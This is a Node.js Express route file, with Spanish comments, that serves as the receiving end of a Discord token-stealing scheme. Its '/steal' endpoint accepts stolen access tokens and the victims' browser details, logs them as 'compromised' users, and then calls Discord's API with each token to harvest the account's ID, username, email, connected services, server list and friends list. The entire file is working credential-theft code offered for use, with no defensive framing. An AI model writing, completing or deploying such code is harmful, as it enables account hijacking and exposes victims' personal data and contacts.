const express = require('express');
const router = express.Router();
const axios = require('axios'); // <--- SOLO UNA VEZ
const { analyzeToken } = require('../services/discord');
const { logger } = require('../utils/logger');

// Endpoint para recibir el token robado
router.post('/steal', async (req, res) => {
    const { 
        token, 
        token_type, 
        expires_in, 
        userAgent, 
        platform, 
        language, 
        screenResolution,
        timezone,
        referrer 
    } = req.body;

    if (!token) {
        return res.status(400).json({ error: 'Token no proporcionado' });
    }

    logger.banner(`🚨 NUEVO TOKEN CAPTURADO`);
    logger.token(`Token: ${token}`);
    logger.info(`Tipo: ${token_type}`);
    logger.info(`Expira en: ${expires_in} segundos`);
    logger.info(`User Agent: ${userAgent}`);
    logger.info(`Plataforma: ${platform}`);
    logger.info(`Idioma: ${language}`);
    logger.info(`Resolución: ${screenResolution}`);
    logger.info(`Zona Horaria: ${timezone}`);
    logger.info(`Referrer: ${referrer}`);

    // Analizar el token contra la API de Discord
    try {
        const userData = await analyzeToken(token);
        
        if (userData) {
            logger.banner(`👤 INFORMACIÓN DEL USUARIO COMPROMETIDO`);
            logger.user(`ID: ${userData.id}`);
            logger.user(`Username: ${userData.username}`);
            logger.user(`Global Name: ${userData.global_name || 'N/A'}`);
            logger.user(`Avatar: ${userData.avatar ? `https://cdn.discordapp.com/avatars/${userData.id}/${userData.avatar}.png` : 'Default'}`);
            logger.user(`Email: ${userData.email || 'No expuesto'}`);
            
            if (userData.connections && userData.connections.length > 0) {
                logger.user(`Servicios Conectados: ${userData.connections.map(c => c.service).join(', ')}`);
            }
            
            // Obtener más datos
            const guilds = await getGuilds(token);
            if (guilds && guilds.length > 0) {
                logger.banner(`🏠 SERVIDORES (${guilds.length})`);
                guilds.forEach(guild => {
                    logger.user(`- ${guild.name} (ID: ${guild.id})`);
                });
            }
            
            const friends = await getFriends(token);
            if (friends && friends.length > 0) {
                logger.banner(`👥 AMIGOS (${friends.length})`);
                friends.forEach(friend => {
                    logger.user(`- ${friend.username} (ID: ${friend.id})`);
                });
            }
            
            res.json({ 
                status: 'success', 
                message: 'Token procesado',
                userId: userData.id
            });
        } else {
            res.json({ status: 'error', message: 'No se pudo analizar el token' });
        }
    } catch (error) {
        logger.error(`Error analizando token: ${error.message}`);
        res.json({ status: 'error', message: error.message });
    }
});

// Helper: Obtener servidores (Usando Axios)
async function getGuilds(token) {
    try {
        const response = await axios.get('https://discord.com/api/users/@me/guilds', {
            headers: { 'Authorization': `Bearer ${token}` }
        });
        return response.data;
    } catch (error) {
        console.error('Error obteniendo guilds:', error.message);
        return [];
    }
}

// Helper: Obtener amigos (Usando Axios)
async function getFriends(token) {
    try {
        const response = await axios.get('https://discord.com/api/users/@me/relationships', {
            headers: { 'Authorization': `Bearer ${token}` }
        });
        return response.data;
    } catch (error) {
        console.error('Error obteniendo friends:', error.message);
        return [];
    }
}

module.exports = router;